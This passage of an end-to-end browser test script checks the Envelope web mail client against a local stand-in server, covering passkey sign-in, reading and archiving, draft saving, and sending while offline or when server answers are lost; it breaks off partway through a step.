// Test of the web app: the built app (bun run build:web) against the stand-in server
// (scripts/web-server.mjs), in Chromium: accounts, passkeys, reading, writing, being offline,
// two tabs, agents that ask, and hostile mail. At the end it says how long things took.
// Usage: bun run build:web && bun run e2e:web   (CHROMIUM=/path/to/chromium, DIST=another folder,
// SHOTS=folder for pictures, ONLY="part of a name" for some of the steps, JOBS=1 for all of them one after the
// other instead of several groups at once, PART=2 for the second group alone)
import { spawn } from 'node:child_process';
import { mkdirSync } from 'node:fs';
import { availableParallelism } from 'node:os';
import { chromium } from 'playwright';
import { inParts } from './parts.mjs';

const PORT = Number(process.env.PORT ?? 18620);

// The steps are in groups that can do without each other. Each needs the first few, which sign in and add a
// mailbox, and has a server and a browser of its own.
const GROUPS = 7;
const jobs = Number(process.env.JOBS) || Math.max(2, Math.floor(availableParallelism() / 3));
if (!process.env.PART && !process.env.ONLY && jobs > 1) {
  await inParts(import.meta.url, Array.from({ length: GROUPS }, (_, i) => i + 1), jobs, (i) => ({ PORT: String(PORT + 1 + i) }));
}
const part = Number(process.env.PART ?? 0);
/** Which group the next steps are in. The first ones are in every one. */
let group = 0;

const url = `http://localhost:${PORT}`;
const server = spawn('bun', [new URL('./web-server.mjs', import.meta.url).pathname], { env: { ...process.env, PORT: String(PORT) }, stdio: ['ignore', 'pipe', 'inherit'] });
await new Promise((ready, no) => {
  server.stdout.on('data', ready);
  server.on('exit', () => no(new Error('the stand-in server did not start')));
});

const post = (path, body = {}) => fetch(`${url}/stand-in/${path}`, { method: 'POST', body: JSON.stringify(body) }).then((r) => (r.status === 204 ? null : r.json()));
const state = () => fetch(`${url}/stand-in/state`).then((r) => r.json());

const shots = process.env.SHOTS;
if (shots) mkdirSync(shots, { recursive: true });
const browser = await chromium.launch({ executablePath: process.env.CHROMIUM || undefined });
const problems = [];
/** What a step provokes and the browser reports by itself. */
let expected = /$^/;
/** What it always reports: that nobody is signed in, and that the page's policy stopped a <base> of the hostile mail. */
const usual = (m) => (/401/.test(m.text()) && m.location().url === `${url}/api/session`) || /base URI to .* violates/.test(m.text());

/** The browser asks whether to leave the page, and the person does. */
let leaves = false;

function watch(p) {
  p.on('pageerror', (e) => problems.push(`page error: ${e.message}`));
  // What the app says in the console has gone wrong as well.
  const wrong = (m) => m.type() === 'error' || (m.type() === 'warning' && m.text().startsWith('envelope:'));
  p.on('console', (m) => wrong(m) && !expected.test(m.text()) && !usual(m) && problems.push(`console ${m.type()}: ${m.text()} (${m.location().url})`));
  p.on('dialog', (d) => {
    if (leaves && d.type() === 'beforeunload') return d.accept();
    problems.push(`browser dialog: ${d.message()}`);
    d.dismiss();
  });
  return p;
}

/** A browser of its own, with a key store that answers every question with yes. */
async function person(options = {}) {
  const context = await browser.newContext({ viewport: { width: 1440, height: 900 }, locale: 'en-US', serviceWorkers: 'allow', ...options });
  context.setDefaultTimeout(12_000);
  const page = watch(await context.newPage());
  const keys = await context.newCDPSession(page);
  await keys.send('WebAuthn.enable');
  const { authenticatorId } = await keys.send('WebAuthn.addVirtualAuthenticator', {
    options: { protocol: 'ctap2', transport: 'internal', hasResidentKey: true, hasUserVerification: true, isUserVerified: true, automaticPresenceSimulation: true },
  });
  return { context, page, keys, authenticatorId };
}

let failed = 0;
let done = 0;
async function step(name, run) {
  if (process.env.ONLY && !process.env.ONLY.split('|').some((some) => name.includes(some))) return;
  if (part && group && part !== group) return;
  const before = problems.length;
  const began = performance.now();
  try {
    let limit;
    await Promise.race([run(), new Promise((_, no) => (limit = setTimeout(() => no(new Error('it does not end')), 100_000)))]);
    clearTimeout(limit);
    if (problems.length > before) throw new Error(problems.slice(before).join('; '));
    done++;
    console.log(`ok   ${name}  (${Math.round(performance.now() - began)} ms)`);
  } catch (e) {
    failed++;
    console.log(`FAIL ${name}\n     ${String(e.message ?? e).split('\n').slice(0, 3).join('\n     ')}`);
    let n = 0;
    for (const p of shots ? browser.contexts().flatMap((c) => c.pages()) : []) await p.screenshot({ path: `${shots}/failed-${failed}-${n++}.png`, timeout: 5000 }).catch(() => {});
    // What it was in the middle of does not trouble the steps after it.
    for (const c of browser.contexts()) if (c !== main.context) await c.close().catch(() => {});
    await main.context.setOffline(false).catch(() => {});
    await post('state', { deaf: null, lose: null, stuck: null, refuse: null, down: false, delay: 0, mute: false });
    await main.page.evaluate(() => sessionStorage.removeItem('envelope.place')).catch(() => {});
    await main.page.goto(url).catch(() => {});
    await main.page.waitForTimeout(1500);
  }
  expected = /$^/;
}
const same = (a, b, what) => {
  if (JSON.stringify(a) !== JSON.stringify(b)) throw new Error(`${what}: ${JSON.stringify(a)}, not ${JSON.stringify(b)}`);
};
const truth = (x, what) => {
  if (!x) throw new Error(what);
};
async function until(check, what, ms = 6000) {
  for (const end = Date.now() + ms; Date.now() < end; await new Promise((r) => setTimeout(r, 60))) if (await check()) return;
  throw new Error(typeof what === 'function' ? await what() : what);
}
const picture = (page, name) => (shots ? page.screenshot({ path: `${shots}/${name}.png` }) : null);

const main = await person();
const { page, context } = main;
const button = (name, p = page) => p.getByRole('button', { name, exact: typeof name === 'string' });
const row = (n, p = page) => p.locator('.list .row').nth(n);
const subject = (p = page) => p.locator('.reader .subject-block h2').innerText().then((s) => s.trim());
/** The subject of a row, by which it is found again. */
const about = (n, p = page) => row(n, p).locator('.subject').innerText().then((s) => s.trim());
const list = (p = page) => p.locator('.list').innerText();
/** Where a message is written. */
const editor = (p = page) => p.locator('.composer .prose, .composer [contenteditable="true"]').first();
/** The commands the server ran since it was asked to forget. */
const commands = async () => (await state()).commands;
const calls = (list) => list.filter((r) => r.path.startsWith('/api/call')).length;
const quiet = async (p = page) => {
  // Reading ahead has ended when nothing was asked for a while.
  let last = -1;
  for (let i = 0; i < 80; i++) {
    const now = (await state()).requests.length;
    if (now === last) return;
    last = now;
    await p.waitForTimeout(350);
  }
};
let recovery = '';

// ----- signing in --------------------------------------------------------------------------

await step('nobody signed in: the page to sign in, without the app behind it', async () => {
  await page.goto(url);
  await button('Sign in with a passkey').waitFor();
  await button('Sign in with Google').waitFor();
  same(await button(/Microsoft/).count(), 0, 'a sign-in that is not offered');
  const loaded = await page.evaluate(() => performance.getEntriesByType('resource').map((r) => r.name));
  const sizes = await Promise.all(loaded.filter((n) => n.endsWith('.js')).map((n) => fetch(n).then((r) => r.text())));
  truth(!sizes.some((text) => text.includes('ProseMirror')), 'the editor is loaded with the page to sign in');
  // What Envelope is stands beside the card, or below it.
  await page.getByRole('heading', { name: /^Envelope brings/ }).waitFor();
  await until(() => page.locator('.about img').evaluate((i) => i.complete && i.naturalWidth > 0), 'the picture did not load');
  const beside = () => page.evaluate(() => document.querySelector('.about').getBoundingClientRect().left > document.querySelector('.card').getBoundingClientRect().right);
  truth(await beside(), 'it is not beside the card');
  await page.setViewportSize({ width: 390, height: 844 });
  truth(!(await beside()), 'it is not below the card');
  await page.keyboard.press('End');
  await until(() => page.getByRole('link', { name: 'Privacy' }).evaluate((a) => a.getBoundingClientRect().bottom <= innerHeight), 'the end of the page is out of reach');
  await page.keyboard.press('Home');
  if (shots) await page.screenshot({ path: `${shots}/sign-in-phone.png`, fullPage: true });
  await page.setViewportSize({ width: 1440, height: 900 });
  await picture(page, 'sign-in');
});

await step('a wrong invite code is refused in words', async () => {
  expected = /403/;
  await button('Create an account').click();
  await page.getByLabel('Invite code').fill('nonsense');
  await page.getByLabel('Your name').fill('Alex Morgan');
  await button('Create account with a passkey').click();
  await page.getByRole('alert').filter({ hasText: 'isn’t valid' }).waitFor();
});

await step('an account with a passkey, then its recovery code to write down', async () => {
  await page.goto(`${url}/?invite=dev`);
  same(await page.getByLabel('Invite code').inputValue(), 'dev', 'the invite code of the address');
  await page.getByLabel('Your name').fill('Alex Morgan');
  await picture(page, 'create');
  await button('Create account with a passkey').click();
  await page.getByRole('heading', { name: 'Write down your recovery code' }).waitFor();
  recovery = await page.locator('output').innerText();
  truth(/^([0-9A-Z]{5}-){4}[0-9A-Z]{5}$/.test(recovery), `the code: ${recovery}`);
  same(await page.evaluate(() => document.activeElement?.textContent), 'Write down your recovery code', 'what is read out first');
  await picture(page, 'recovery');
  // Loaded again before it was written down: a new one, and it says so.
  await page.reload();
  await page.getByText('The one shown before no longer works.').waitFor();
  await until(async () => /^([0-9A-Z]{5}-){4}[0-9A-Z]{5}$/.test(await page.locator('output').innerText()), 'no code');
  truth((await page.locator('output').innerText()) !== recovery, 'it is the code from before');
  recovery = await page.locator('output').innerText();
  await button('I’ve saved it').click();
  await page.getByRole('heading', { name: 'Welcome to Envelope' }).waitFor({ timeout: 15000 });
  same(new URL(page.url()).search, '', 'the address after signing in');
  same(await page.evaluate(() => sessionStorage.getItem('envelope.unwritten')), null, 'it would come back');
});

await step('a mailbox at Google: waiting for its window can be given up', async () => {
  await button(/Get started/).click();
  await page.locator('.prov', { hasText: 'Google' }).click();
  await page.getByText('You sign in on Google’s own page').waitFor();
  const [popup] = await Promise.all([page.waitForEvent('popup'), button('Continue').click()]);
  await popup.getByRole('link', { name: 'Allow' }).waitFor();
  await button('Waiting for Google…').waitFor();
  await picture(page, 'waiting');
  await button('Cancel').click();
  await button('Continue').waitFor();
  same(await page.locator('.error').count(), 0, 'errors about it');
  if (!popup.isClosed()) await popup.close();
});

await step('… and is added through it, though the provider cuts the window off from us', async () => {
  const [popup] = await Promise.all([page.waitForEvent('popup'), button('Continue').click()]);
  await popup.getByRole('link', { name: 'Allow' }).waitFor();
  // Longer than somebody who asks `closed` would wait.
  await page.waitForTimeout(4500);
  await button('Waiting for Google…').waitFor();
  await Promise.all([popup.waitForEvent('close'), popup.getByRole('link', { name: 'Allow' }).click()]);
  await page.getByRole('heading', { name: 'You’re all set' }).waitFor();
  await button(/Open Envelope/).click();
  await row(4).waitFor();
});

// ----- reading ----------------------------------------------------------------------------------
group = 1;

await step('conversations open, and those next to them without asking the server', async () => {
  await quiet();
  await post('forget-requests');
  await row(0).click();
  await page.locator('.reader iframe').first().waitFor();
  const first = await subject();
  await page.locator('body').press('j');
  await until(async () => (await subject()) !== first, 'the next one did not open');
  await page.locator('.reader iframe').first().waitFor();
  const asked = (await commands()).filter((c) => c === 'thread' || c === 'load_bodies');
  same(asked, [], 'bodies asked for again');
});

await step('switching folders shows what was there without asking', async () => {
  const open = (name) => page.locator('.sidebar button', { hasText: name }).first().click();
  await open('Sent');
  await until(async () => /Sent/.test(await list()), 'Sent did not open');
  await row(0).waitFor();
  await open('Inbox');
  await quiet();
  await post('forget-requests');
  await open('Sent');
  await row(0).waitFor();
  await open('Inbox');
  await row(4).waitFor();
  await page.waitForTimeout(300);
  same((await commands()).filter((c) => c === 'threads'), [], 'lists asked for again');
});

await step('what happens elsewhere shows here', async () => {
  const { ok } = await post('call', { command: 'threads', args: { query: { mailbox: { kind: 'unified', role: 'inbox' }, filter: { category: 'people' }, search: null, offset: 0, limit: 5 } } });
  await post('call', { command: 'move_threads', args: { threadIds: [ok.items[0].id], toRole: 'archive', toFolderId: null, target: { kind: 'role', role: 'archive' } } });
  await until(async () => !(await list()).includes(ok.items[0].subject), `"${ok.items[0].subject}" is still in the list`);
});

// ----- writing -------------------------------------------------------------------------------------

await step('archiving reaches the server once, and Undo too', async () => {
  await post('forget-requests');
  const gone = await about(1);
  await row(1).click();
  await page.locator('body').press('e');
  await until(async () => (await commands()).some((c) => /archive|move/.test(c)), 'the server heard nothing');
  await page.waitForTimeout(300);
  same((await commands()).filter((c) => /archive|move/.test(c)).length, 1, 'times it was moved');
  truth(!(await list()).includes(gone), 'it is still in the list');
  await page.locator('body').press('z');
  await until(async () => (await list()).includes(gone), 'Undo did not bring it back');
});

/** A conversation as the server has it, by its subject. */
const known = async (name) => (await post('call', { command: 'threads', args: { query: { mailbox: { kind: 'unified', role: 'inbox' }, filter: {}, search: null, offset: 0, limit: 200 } } })).ok.items.find((x) => x.subject === name);
/** The next request with this command is held up on its way: those after it arrive first. */
const holdUp = (command, ms) => post('state', { stuck: { command, ms } });
const count = async (command) => (await commands()).filter((c) => command.test(c)).length;
const go = (name, p = page) => p.locator('.sidebar button', { hasText: name }).first().click();

await step('changes are made in their order, though the first is held up on its way', async () => {
  // A star, and away with it at once.
  await row(2).click();
  await page.locator('.reader iframe').first().waitFor();
  const name = await subject();
  await quiet();
  const { flagged } = await known(name);
  await post('forget-requests');
  await holdUp('set_flags', 700);
  await page.locator('body').press('s');
  await page.locator('body').press('s');
  await until(async () => (await count(/^set_flags$/)) >= 2, async () => `arrived: ${await commands()}`);
  await page.waitForTimeout(300);
  same((await known(name)).flagged, flagged, 'starred at the server');
  // Archived, and the list asked for again before that has arrived.
  const gone = await about(1);
  await row(1).click();
  await quiet();
  await post('forget-requests');
  await holdUp('(archive|move)_.*', 700);
  await page.locator('body').press('e');
  await go('Sent');
  await go('Inbox');
  for (const end = Date.now() + 1500; Date.now() < end; await page.waitForTimeout(40)) truth(!(await list()).includes(gone), 'it came back into the list');
  const order = (await commands()).filter((c) => /^(threads|archive_|move_)/.test(c));
  truth(/^(archive|move)_/.test(order[0]) && order.includes('threads'), `arrived: ${await commands()}`);
  await page.locator('body').press('z');
  await until(async () => (await list()).includes(gone), 'Undo did not bring it back');
});

await step('what only reads waits for nothing that only reads, nor for long for a change', async () => {
  const search = page.locator('.list .search input');
  const find = async (words) => {
    const start = Date.now();
    await search.fill(words);
    await search.press('Enter');
    await until(async () => (await count(/^threads$/)) > 0, 'the search did not arrive');
    const took = Date.now() - start;
    await page.locator('.list .search .clear').click();
    return took;
  };
  await quiet();
  await post('forget-requests');
  await holdUp('drafts', 3000);
  await go('Drafts');
  await until(async () => !(await state()).stuck, 'the drafts were not asked for');
  truth((await find('the')) < 1500, 'the search waited for the drafts');
  await go('Inbox');
  await row(2).click();
  await quiet();
  await post('forget-requests');
  await holdUp('set_flags', 4500);
  await page.locator('body').press('s');
  await until(async () => !(await state()).stuck, 'the star was not sent');
  const took = await find('the');
  truth(took < 3500, `the search waited ${took} ms for a star`);
  await until(async () => (await count(/^set_flags$/)) === 1, 'the star did not arrive');
  await page.locator('body').press('s');
  await go('Inbox');
});

await step('what is typed after R goes into the reply, also before the server has sent that, and is no shortcut', async () => {
  const discard = () => page.locator('.composer').getByRole('button', { name: /discard/i }).first().click();
  await row(2).click();
  await page.locator('.reader iframe').first().waitFor();
  const name = await subject();
  await quiet();
  const { flagged } = await known(name);
  await post('forget-requests');
  await holdUp('compose_reply', 700);
  await page.locator('body').press('r');
  // E archives, S stars, # deletes.
  await page.keyboard.type('es ist #1.', { delay: 40 });
  await editor().waitFor();
  await page.keyboard.type(' Bis dann', { delay: 40 });
  same(await editor().locator('p').first().innerText(), 'es ist #1. Bis dann', 'written');
  same((await commands()).filter((c) => /archive|move|trash|delete/.test(c)).length, 0, 'times it was moved');
  same((await known(name)).flagged, flagged, 'starred');
  await discard();
  // Forwarded: it begins with whom to.
  await holdUp('compose_reply', 700);
  await page.locator('body').press('f');
  await page.keyboard.type('maya', { delay: 40 });
  const to = page.locator('.composer .chips input').first();
  await until(async () => (await to.inputValue()) === 'maya', async () => `whom to: “${await to.inputValue()}”`);
  await discard();
  await quiet();
});

group = 2;
await step('a message closed while it is being saved is one draft, and sent it is none', async () => {
  const drafts = async (name) => (await post('call', { command: 'drafts', args: {} })).ok.filter((d) => d.data.subject === name).length;
  const write = async (name) => {
    await post('forget-requests');
    await holdUp('save_draft', 900);
    await page.locator('body').press('c');
    await page.locator('.composer .chips input').first().fill('maya@example.com');
    await page.locator('.composer .subject input').fill(name);
    await editor().fill('A line');
    await until(async () => !(await state()).stuck, 'nothing was saved');
  };
  await write('Closed too soon');
  await page.locator('.composer').getByRole('button', { name: 'Close (Esc)' }).click();
  await until(async () => (await count(/^save_draft$/)) === 2, async () => `arrived: ${await commands()}`);
  same(await drafts('Closed too soon'), 1, 'drafts');
  await write('Sent too soon');
  await page.keyboard.press('Control+Enter');
  await until(async () => (await count(/^send$/)) === 1, async () => `arrived: ${await commands()}`);
  same(await drafts('Sent too soon'), 0, 'drafts left behind');
});

await step('an answer gets lost: a message goes out once, a change is made once, also over a reload', async () => {
  expected = /502|ERR_|Failed to load/;
  await quiet();
  await until(async () => !(await page.getByText('Sending…').count()), 'the step before is still sending', 15_000);
  await post('forget-requests');
  await post('state', { lose: 'send', repeats: 0 });
  await page.locator('body').press('c');
  await page.locator('.composer .chips input').first().fill('maya@example.com');
  await page.locator('.composer .subject input').fill('Only once');
  await editor().fill('A line');
  await page.keyboard.press('Control+Enter');
  await until(async () => (await state()).repeats >= 2, 'it was not asked for again', 12_000);
  await post('state', { lose: null });
  await page.getByText('Sending…').first().waitFor();
  same(await count(/^send$/), 1, 'times it was sent');
  same((await post('call', { command: 'outbox', args: {} })).ok.filter((x) => x.subject === 'Only once').length, 1, 'messages in the outbox');

  // Archived, and no answer comes; then there is no network, and the page is loaded again.
  const gone = await about(1);
  await row(1).click();
  await quiet();
  await post('forget-requests');
  await post('state', { lose: '(archive|move)_.*', repeats: 0 });
  await page.locator('body').press('e');
  await until(async () => (await count(/^(archive|move)_/)) === 1, 'it did not arrive');
  await context.setOffline(true);
  await page.waitForTimeout(1000);
  await post('state', { lose: null, repeats: 0 });
  await page.reload();
  await row(4).waitFor({ timeout: 10_000 });
  truth(!(await list()).includes(gone), 'it came back after loading again');
  await context.setOffline(false);
  await until(async () => (await state()).repeats >= 1, 'it was not asked for again', 15_000);
  await page.waitForTimeout(300);
  same(await count(/^(archive|move)_/), 1, 'times it was made');
  same((await state()).problems, [], 'what the server found wrong');
});

await step('no answer for ten minutes: sent again by hand it still goes out once, and changed it takes the place of the first', async () => {
  // The clock is the test's, and tries to get into the frames of the mail as well.
  expected = /502|ERR_|Failed to load|Blocked script execution/;
  const { page: p, context } = await person();
  await p.goto(url);
  await p.evaluate(() => fetch('/stand-in/enter', { method: 'POST' }));
  await p.clock.install();
  await p.goto(url);
  await row(4, p).waitFor();
  const lost = async (name) => {
    await post('forget-requests');
    await post('state', { lose: 'send', repeats: 0 });
    await p.locator('body').press('c');
    await p.locator('.composer .chips input').first().fill('maya@example.com');
    await p.locator('.composer .subject input').fill(name);
    await editor(p).fill('As it was');
    await p.keyboard.press('Control+Enter');
    await until(async () => (await state()).repeats >= 1, 'it was not asked for again', 12_000);
    await p.clock.fastForward('10:00');
    await p.getByText('nobody can say whether your message was sent').first().waitFor();
    await p.locator('.composer').waitFor();
    await post('state', { lose: null });
  };
  const waiting = async (name) => (await post('call', { command: 'outbox', args: {} })).ok.filter((x) => x.subject === name).length;
  const drafts = async (name) => (await post('call', { command: 'drafts', args: {} })).ok.filter((d) => d.data.subject === name).length;
  const sentAs = async (name) => (await state()).sent.filter((s) => s === name).length;

  await lost('Sent by hand again');
  await p.locator('.composer .subject input').press('Control+Enter');
  await p.getByText('Sending…').first().waitFor();
  same([await sentAs('Sent by hand again'), await waiting('Sent by hand again')], [1, 1], 'times it was sent, and is in the outbox');
  await until(async () => (await drafts('Sent by hand again')) === 0, 'a draft of it stayed');

  await lost('Changed since');
  await editor(p).fill('As it should be');
  await p.locator('.composer .subject input').press('Control+Enter');
  await until(async () => (await sentAs('Changed since')) === 2, 'the new text was not sent');
  await until(async () => (await waiting('Changed since')) === 1 && (await drafts('Changed since')) === 0, 'the first is still there');
  await context.close();
});

await step('Send while the server is away: it says so, goes out once, and its text outlives the page', async () => {
  expected = /502|ERR_|Failed to load/;
  const drafts = async (name) => (await post('call', { command: 'drafts', args: {} })).ok.filter((d) => d.data.subject === name);
  const waiting = async (name) => (await post('call', { command: 'outbox', args: {} })).ok.filter((x) => x.subject === name).length;
  const send = async (name) => {
    await page.locator('body').press('c');
    await page.locator('.composer .chips input').first().fill('sam@example.com');
    await page.locator('.composer .subject input').fill(name);
    await editor().fill('Written in a tunnel');
    await post('state', { down: true });
    await page.keyboard.press('Control+Enter');
    await page.getByText('Not sent yet').waitFor();
  };
  await send('Through the tunnel');
  await picture(page, 'send-away');
  await post('state', { down: false });
  await until(async () => (await waiting('Through the tunnel')) === 1, 'it did not go out', 20_000);
  await page.locator('.toast', { hasText: 'Not sent yet' }).waitFor({ state: 'detached' });
  await until(async () => (await drafts('Through the tunnel')).length === 0, 'the draft that kept it is still there');
  same(await waiting('Through the tunnel'), 1, 'times it goes out');
  await send('Lost in the tunnel');
  leaves = true;
  await page.reload();
  leaves = false;
  await row(4).waitFor();
  same(await waiting('Lost in the tunnel'), 0, 'times it went out');
  await post('state', { down: false });
  await until(async () => (await drafts('Lost in the tunnel'))[0]?.data.html.includes('Written in a tunnel'), 'the text is lost', 20_000);
  same((await drafts('Lost in the tunnel')).length, 1, 'drafts of it');
});

group = 3;
await step('sent while the server is known to be away, and the page closed at once: the draft is there, also where Drafts was never opened', async () => {
  expected = /502|ERR_|Failed to load/;
  const { page: p, context } = await person();
  await p.goto(url);
  await p.evaluate(() => fetch('/stand-in/enter', { method: 'POST' }));
  await p.goto(url);
  await row(4, p).waitFor();
  await p.waitForTimeout(3000);
  await p.locator('body').press('c');
  await p.locator('.composer .chips input').first().fill('sam@example.com');
  await p.locator('.composer .subject input').fill('Shut at once');
  await post('state', { down: true });
  await p.getByRole('status').filter({ hasText: 'Envelope can’t be reached' }).waitFor({ timeout: 20_000 });
  await editor(p).fill('Written in a tunnel');
  await p.keyboard.press('Control+Enter');
  // Until then it is in the composer, which asks for the keys of the recipients first.
  await p.locator('.composer').waitFor({ state: 'detached' });
  await p.getByText('Not sent yet').waitFor({ timeout: 500 });
  leaves = true;
  await p.reload();
  leaves = false;
  await row(4, p).waitFor();
  await p.locator('.sidebar button', { hasText: 'Drafts' }).first().click();
  const there = p.locator('.list .row', { hasText: 'Shut at once' });
  await there.waitFor();
  await post('state', { down: false });
  await until(async () => (await post('call', { command: 'drafts', args: {} })).ok.some((d) => d.data.subject === 'Shut at once'), 'it does not arrive', 20_000);
  await p.waitForTimeout(1000);
  same(await there.count(), 1, 'rows of it');
  await context.close();
});

await step('a full mailbox is said once, in the language of the person', async () => {
  const accounts = (await post('call', { command: 'accounts', args: {} })).ok;
  const say = (state) => Promise.all(accounts.map((a) => post('event', { type: 'syncStatus', accountId: a.id, sync: state })));
  await say({ state: 'error', message: 'Your mailbox on the server is full. Delete some mail in Envelope to make room.', failures: 1 });
  const said = page.locator('.alert', { hasText: 'empty the Trash to make room' });
  await said.waitFor();
  same(await said.count(), 1, 'times it is said');
  await picture(page, 'full');
  await said.getByRole('button', { name: 'Dismiss' }).click();
  await page.waitForTimeout(300);
  same(await said.count(), 0, 'it is said again');
  await say({ state: 'error', message: 'network error: connection reset by peer', failures: 1 });
  await page.locator('.sidebar .status[title="The server can’t be reached: connection reset by peer"]').first().waitFor();
  await say({ state: 'idle' });
});

await step('a draft that was sent or thrown away on another device', async () => {
  const mine = async (name) => (await post('call', { command: 'drafts', args: {} })).ok.find((d) => d.data.subject === name);
  const write = async (name) => {
    await page.locator('body').press('c');
    await page.locator('.composer .subject input').fill(name);
    await editor().fill('Here first');
    await until(async () => !!(await mine(name)), 'nothing was saved');
    await page.getByText('Saved', { exact: true }).waitFor();
    return (await mine(name)).id;
  };
  await post('call', { command: 'delete_draft', args: { id: await write('Gone meanwhile') } });
  await page.locator('.composer').waitFor({ state: 'detached' });
  await page.locator('.toast', { hasText: 'Gone meanwhile' }).getByRole('button', { name: 'Undo' }).click();
  await until(async () => (await editor().innerText().catch(() => '')).includes('Here first'), 'Undo does not bring it back');
  await page.locator('.composer').getByRole('button', { name: /discard/i }).first().click();
  const id = await write('Gone while writing');
  await editor().press('End');
  await page.keyboard.type(' and more');
  await post('call', { command: 'delete_draft', args: { id } });
  await page.locator('.toast', { hasText: 'kept as a new draft' }).waitFor();
  await until(async () => (await mine('Gone while writing'))?.data.html.includes('and more'), 'the last words are in no draft');
  await page.locator('.composer').getByRole('button', { name: /discard/i }).first().click();
});

await step('a draft written on another device shows here; written on both, both stay', async () => {
  const mine = async (name) => (await post('call', { command: 'drafts', args: {} })).ok.filter((d) => d.data.subject === name);
  const elsewhere = async (d, html) => {
    const args = { id: d.id, upload: false, data: { ...d.data, html, writer: 'phone', seen: d.updatedAt } };
    same((await post('call', { command: 'save_draft', args })).ok, d.id, 'the draft the phone saved');
  };
  const composer = page.locator('.composer');
  await page.locator('body').press('c');
  await composer.locator('.subject input').fill('Two hands');
  await editor().fill('From the laptop');
  await until(async () => (await mine('Two hands')).length === 1, 'nothing was saved');
  await page.getByText('Saved', { exact: true }).waitFor();

  // Nothing is typed here: it shows what the phone wrote, and goes on from there.
  await elsewhere((await mine('Two hands'))[0], '<p>From the phone</p>');
  await until(async () => (await editor().innerText()).trim() === 'From the phone', async () => `it shows ${await editor().innerText()}`);
  await editor().press('End');
  await page.keyboard.type(' and the laptop');
  await until(async () => (await mine('Two hands'))[0].data.html.includes('From the phone and the laptop'), 'what was typed then is not saved');
  same((await mine('Two hands')).length, 1, 'drafts of it');

  // Typed on both at the same moment: this one is another draft from then on, and says so.
  await page.getByText('Saved', { exact: true }).waitFor();
  const [there] = await mine('Two hands');
  await editor().press('End');
  await page.keyboard.type(', again');
  await elsewhere(there, '<p>Only on the phone</p>');
  await page.locator('.toast', { hasText: 'kept as a draft of its own' }).waitFor();
  await page.keyboard.type(' and again');
  const texts = async () => (await mine('Two hands')).map((d) => d.data.html.replace(/<[^>]+>/g, '')).sort();
  await until(async () => (await texts()).some((t) => t.includes('again and again')), async () => `drafts: ${JSON.stringify(await texts())}`);
  same((await texts()).length, 2, 'drafts of it');
  truth((await texts()).includes('Only on the phone'), `what the phone wrote is gone: ${JSON.stringify(await texts())}`);
  await composer.getByRole('button', { name: /discard/i }).first().click();
  await post('call', { command: 'delete_draft', args: { id: there.id } });
});

await step('the mail server went away in the middle of a message: the person decides', async () => {
  const name = 'On its way out';
  const from = (await post('call', { command: 'identities', args: {} })).ok[0];
  await post('call', {
    command: 'send',
    args: { draftId: null, delayMs: 60_000, sendAt: null, data: { ...from.draft, accountId: from.accountId, identityId: from.id, to: [{ name: null, email: 'sam@example.com' }], cc: [], bcc: [], subject: name, html: '<p>Hello</p>', attachments: [], inReplyTo: null, references: [] } },
  });
  await post('unclear');
  await page.locator('.toast', { hasText: 'may have been sent or not' }).waitFor();
  await page.locator('.sidebar button', { hasText: 'Outbox' }).click();
  const item = page.locator('.item', { hasText: 'It may have been sent.' });
  await item.waitFor();
  await picture(page, 'outbox');
  await item.getByRole('button', { name: 'Send again' }).waitFor();
  await item.getByRole('button', { name: /^Edit/ }).click();
  await until(async () => (await page.locator('.composer .subject input').inputValue()) === name, 'it is not back in the drafts');
  await page.locator('.composer').getByRole('button', { name: /discard/i }).first().click();
});

await step('Microsoft put the main address in the place of an alias: that is said, and stays', async () => {
  await post('event', { type: 'senderReplaced', accountId: 1, wanted: 'hello@lumen.example', used: 'alex@lumen.example' });
  const said = page.locator('.toast', { hasText: 'was sent from alex@lumen.example, not from hello@lumen.example' });
  await said.waitFor();
  await said.getByRole('button', { name: 'Dismiss' }).click();
  await said.waitFor({ state: 'detached' });
});

await step('a newer version is said once in a browser, too, and what it brought is there to read', async () => {
  const said = page.locator('.toast', { hasText: 'Envelope was updated to' });
  await post('call', { command: 'settings_set', args: { key: 'lastVersion', value: '0.7.0' } });
  await page.goto(url);
  await said.getByRole('button', { name: 'See what’s new' }).click();
  const news = page.getByRole('dialog', { name: 'What’s new' });
  await news.locator('article h3', { hasText: /^Envelope \d+\.\d+\.\d+$/ }).first().waitFor();
  await picture(page, 'whats-new');
  await page.keyboard.press('Escape');
  await news.waitFor({ state: 'detached' });
  await page.reload();
  await row(4).waitFor();
  await page.waitForTimeout(700);
  same(await said.count(), 0, 'said again');
  // Another device may have a newer one: that is not taken back by this page.
  await post('call', { command: 'settings_set', args: { key: 'lastVersion', value: '99.0.0' } });
  await page.reload();
  await row(4).waitFor();
  await page.waitForTimeout(700);
  same([await said.count(), (await post('call', { command: 'settings_get', args: {} })).ok.lastVersion], [0, '99.0.0'], 'with an older page');
});

await step('a draft is written, saved and there after loading the page again', async () => {
  await page.locator('body').press('c');
  await page.locator('.composer').waitFor();
  await page.locator('.composer .subject input').fill('Minutes of the meeting');
  await post('forget-requests');
  await editor().fill('Kept on the way');
  await until(async () => (await commands()).includes('save_draft'), 'no draft was saved');
  await page.waitForTimeout(400);
  // The last words, too, though the page goes before they are saved.
  await editor().press('End');
  await page.keyboard.type(' to the last word');
  await page.reload();
  await row(4).waitFor();
  const kept = async () => (await post('call', { command: 'drafts', args: {} })).ok.find((d) => d.data.subject === 'Minutes of the meeting')?.data.html;
  await until(async () => (await kept())?.includes('to the last word'), async () => `what is kept: ${await kept()}`);
  await page.locator('.sidebar button', { hasText: 'Drafts' }).first().click();
  await page.locator('.list .row', { hasText: 'Minutes of the meeting' }).waitFor();
  await page.locator('.sidebar button', { hasText: 'Inbox' }).first().click();
});

group = 4;
await step('last words that did not get through as the page went: the next page saves them, once, and over nothing newer', async () => {
  const name = 'Written on the way out';
  const all = async () => (await post('call', { command: 'drafts', args: {} })).ok;
  const texts = async () => (await all()).filter((d) => d.data.subject === name).map((d) => d.data.html);
  const noted = () => page.evaluate(() => Object.keys(localStorage).filter((k) => k.startsWith('envelope-saving-')).length);
  await page.locator('body').press('c');
  await page.locator('.composer').waitFor();
  await page.locator('.composer .subject input').fill(name);
  await editor().fill('Kept');
  await until(async () => (await texts()).length === 1 && (await noted()) === 0, 'no draft was saved');
  await post('state', { deaf: 'save_draft' });
  await editor().press('End');
  await page.keyboard.type(' to the last word');
  await page.goto(`${url}/privacy`);
  truth(!(await texts())[0].includes('last word'), 'the server heard them after all');
  await post('state', { deaf: null });
  await page.goto(url);
  await until(async () => (await texts())[0].includes('to the last word'), async () => `what is kept: ${await texts()}`);
  same((await texts()).length, 1, 'drafts of it');
